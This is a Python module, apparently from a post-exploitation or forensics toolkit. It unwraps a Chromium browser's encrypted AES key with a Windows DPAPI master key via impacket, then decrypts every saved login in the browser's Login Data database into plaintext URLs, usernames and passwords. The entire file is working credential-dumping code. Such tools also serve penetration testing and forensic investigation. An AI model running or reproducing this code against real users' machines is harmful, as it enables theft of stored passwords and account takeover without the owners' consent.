import os
import re
import json
import base64
import sqlite3
import tempfile
import subprocess
from Cryptodome.Cipher import AES

try:
    from impacket.dpapi import DPAPI_BLOB
    _IMPACKET_DPAPI = True
except ImportError:
    _IMPACKET_DPAPI = False


def _run_command(cmd, timeout=60):
    try:
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
        return result.stdout, result.stderr, result.returncode
    except Exception as e:
        return "", str(e), -1


def _clean_hex(s):
    """Strip 0x, whitespace, ':'/'-' and make length even."""
    s = s.strip()
    s = re.sub(r'^0x', '', s, flags=re.IGNORECASE)
    s = re.sub(r'[^0-9a-fA-F]', '', s)
    if len(s) % 2:
        s = s[:-1]
    return s


def _extract_key_from_unprotect(stdout):
    """
    Pull the decrypted AES key (32 bytes) out of 'impacket-dpapi unprotect' output.

    Fallback for impacket builds without '-outfile'. Tries, in order:
      1) 'Decrypted key: 0x...' / 'data: <hex>' line
      2) hexdump after 'Successfully decrypted data' (first 32 bytes)
    Returns bytes or None.
    """
    # 1) Explicit "Decrypted key: 0x..." / "data: <hex>"
    m = re.search(r'(?:Decrypted|data)\s*:\s*(0x)?([0-9a-fA-F]+)', stdout, re.IGNORECASE)
    if m:
        h = _clean_hex(m.group(2))
        if len(h) >= 64:  # 32 bytes
            return bytes.fromhex(h[:64])

    # 2) Hexdump: take the first 32 bytes after the header line.
    if 'Successfully decrypted data' in stdout:
        hex_bytes = []
        for line in stdout.splitlines():
            # drop a leading offset column (e.g. "0000  ", "00000000  ")
            line = re.sub(r'^\s*[0-9a-fA-F]{4,8}\s+', ' ', line)
            for tok in re.findall(r'\b[0-9a-fA-F]{2}\b', line):
                hex_bytes.append(tok)
                if len(hex_bytes) == 32:
                    break
            if len(hex_bytes) == 32:
                break
        if len(hex_bytes) == 32:
            return bytes.fromhex(''.join(hex_bytes))

    return None


def _unprotect_local_state_key(encrypted_key_b64, masterkey_hex, log_debug=None):
    """Unwrap os_crypt.encrypted_key with one DPAPI master key.

    Returns (aes_key, err). The raw key is read from 'impacket-dpapi unprotect
    -outfile'; hexdump parsing is kept only as a fallback for older impacket.
    """
    def _dbg(msg):
        if log_debug:
            log_debug(msg)

    raw = base64.b64decode(encrypted_key_b64)
    if raw.startswith(b'DPAPI'):
        enc_key = raw[5:]
    else:
        # No DPAPI marker: pass the blob through instead of silently
        # dropping the first 5 bytes.
        enc_key = raw
    if not enc_key:
        return None, "empty DPAPI blob in Local State"

    # Prefer the impacket API: no subprocess, no argv secrets, no hexdump
    # parsing. The CLI below is only a fallback for old/broken installs.
    if _IMPACKET_DPAPI:
        try:
            mk_hex = masterkey_hex[2:] if masterkey_hex.lower().startswith('0x') else masterkey_hex
            mk = bytes.fromhex(mk_hex)
            decrypted = DPAPI_BLOB(enc_key).decrypt(mk, entropy=None)
            if decrypted and len(decrypted) in (16, 24, 32):
                _dbg(f"chromium: unprotect via impacket API (key_len={len(decrypted)})")
                return decrypted, None
            _dbg("chromium: impacket API unprotect returned no key")
        except Exception as e:
            _dbg(f"chromium: impacket API unprotect failed: {e}")

    tmp_in = tmp_out = None
    try:
        fd, tmp_in = tempfile.mkstemp(prefix='dpapi_blob_')
        with os.fdopen(fd, 'wb') as fh:
            fh.write(enc_key)

        fd, tmp_out = tempfile.mkstemp(prefix='dpapi_key_')
        os.close(fd)
        os.unlink(tmp_out)  # impacket creates the output file itself

        cmd = ['impacket-dpapi', 'unprotect', '-file', tmp_in,
               '-key', masterkey_hex, '-outfile', tmp_out]
        stdout, stderr, rc = _run_command(cmd)

        aes_key = None
        if rc == 0 and os.path.isfile(tmp_out) and os.path.getsize(tmp_out) > 0:
            with open(tmp_out, 'rb') as fh:
                aes_key = fh.read()
            if len(aes_key) not in (16, 24, 32):
                aes_key = None

        if aes_key is None:
            # Older impacket builds may not support -outfile (argparse prints
            # usage). Retry without it and parse the stdout hexdump.
            cmd = ['impacket-dpapi', 'unprotect', '-file', tmp_in,
                   '-key', masterkey_hex]
            stdout2, stderr2, rc2 = _run_command(cmd)
            aes_key = _extract_key_from_unprotect(stdout2)
            if aes_key is None:
                # The fallback output is the meaningful error (the first
                # attempt may contain only argparse usage).
                stdout, stderr = stdout2, stderr2
            else:
                _dbg(f"chromium: unprotect -outfile rc={rc}; used stdout fallback")

        if aes_key is None:
            lines = []
            for src, stream in (("stdout", stdout or ""), ("stderr", stderr or "")):
                for line in stream.splitlines():
                    s = line.strip()
                    if not s:
                        continue
                    if s.startswith("Impacket v") or s.startswith("Copyright"):
                        continue
                    lines.append((src, line))
            if lines:
                _dbg("chromium: unprotect failed — raw output:")
                for src, line in lines:
                    if src == "stderr":
                        _dbg(f"  stderr: {line}")
                    else:
                        _dbg(f"  {line}")

            detail = ""
            for stream in (stderr or "", stdout or ""):
                for line in stream.splitlines():
                    s = line.strip()
                    if not s:
                        continue
                    if s.startswith("Impacket v") or s.startswith("Copyright"):
                        continue
                    detail = s
                    break
                if detail:
                    break
            if not detail:
                detail = "no output from impacket-dpapi unprotect"
            return None, f"unprotect failed: {detail[:300]}"

        return aes_key, None
    finally:
        for path in (tmp_in, tmp_out):
            if path and os.path.exists(path):
                try:
                    os.unlink(path)
                except OSError:
                    pass


def extract_local_state_key(local_state_path, masterkey_hex, log_debug=None):
    """Decrypt Local State with ONE master key and return (aes_key, err)."""
    try:
        if not os.path.isfile(local_state_path):
            return None, "Local State missing"
        if os.path.getsize(local_state_path) == 0:
            return None, "Local State is empty"

        with open(local_state_path, 'r', encoding='utf-8') as f:
            ls = json.load(f)

        if 'os_crypt' not in ls:
            return None, "Local State has no os_crypt"
        if 'app_bound_encrypted_key' in ls['os_crypt']:
            return None, "App-Bound Encryption (v20) — use v20 path"
        if 'encrypted_key' not in ls['os_crypt']:
            return None, "Local State has no encrypted_key"

        aes_key, err = _unprotect_local_state_key(
            ls['os_crypt']['encrypted_key'], masterkey_hex, log_debug
        )
        if err:
            return None, err
        if len(aes_key) not in (16, 24, 32):
            return None, f"unexpected AES key length: {len(aes_key)}"
        return aes_key, None
    except Exception as e:
        return None, str(e)


def decrypt_chromium_with_key(login_data_path, aes_key, log_debug=None):
    """Decrypt every v10/v11 entry in one Login Data file with the legacy AES key.

    Returns ([(url, username, password), ...], err). GCM tags are verified;
    entries that fail authentication (wrong key, another format) are skipped.
    """
    def _dbg(msg):
        if log_debug:
            log_debug(msg)

    try:
        if not os.path.isfile(login_data_path):
            return None, "Login Data missing"
        if os.path.getsize(login_data_path) == 0:
            return None, "Login Data is empty"

        conn = sqlite3.connect(login_data_path)
        cur = conn.cursor()
        cur.execute("SELECT origin_url, username_value, password_value FROM logins")
        results = []
        skipped = 0
        for url, username, ciphertext in cur.fetchall():
            if not url or not username or not ciphertext:
                continue
            blob = bytes(ciphertext)
            prefix = blob[:3]
            if prefix not in (b'v10', b'v11'):
                _dbg(f"chromium: skip {url!r}: unsupported prefix {prefix!r}")
                skipped += 1
                continue
            if len(blob) < 3 + 12 + 16:
                _dbg(f"chromium: skip {url!r}: blob too short ({len(blob)} bytes)")
                skipped += 1
                continue
            nonce = blob[3:15]
            tag = blob[-16:]
            enc_pass = blob[15:-16]
            try:
                cipher = AES.new(aes_key, AES.MODE_GCM, nonce=nonce)
                dec_pass = cipher.decrypt_and_verify(enc_pass, tag).decode(
                    'utf-8', errors='ignore'
                )
                results.append((url, username, dec_pass))
            except Exception as e:
                _dbg(f"chromium: GCM auth failed for {url!r}: {e}")
                skipped += 1
                continue
        cur.close()
        conn.close()
        if skipped:
            _dbg(f"chromium: {login_data_path}: skipped {skipped} entry(ies) "
                 f"(non-v10/v11 or GCM authentication failed)")
        return results, None
    except Exception as e:
        return None, str(e)


def decrypt_chromium_with_masterkey(local_state_path, login_data_path, masterkey_hex,
                                    log_debug=None):
    """Backward-compatible one-shot helper: Local State + one Login Data file."""
    aes_key, err = extract_local_state_key(local_state_path, masterkey_hex, log_debug)
    if err:
        return None, err
    return decrypt_chromium_with_key(login_data_path, aes_key, log_debug)
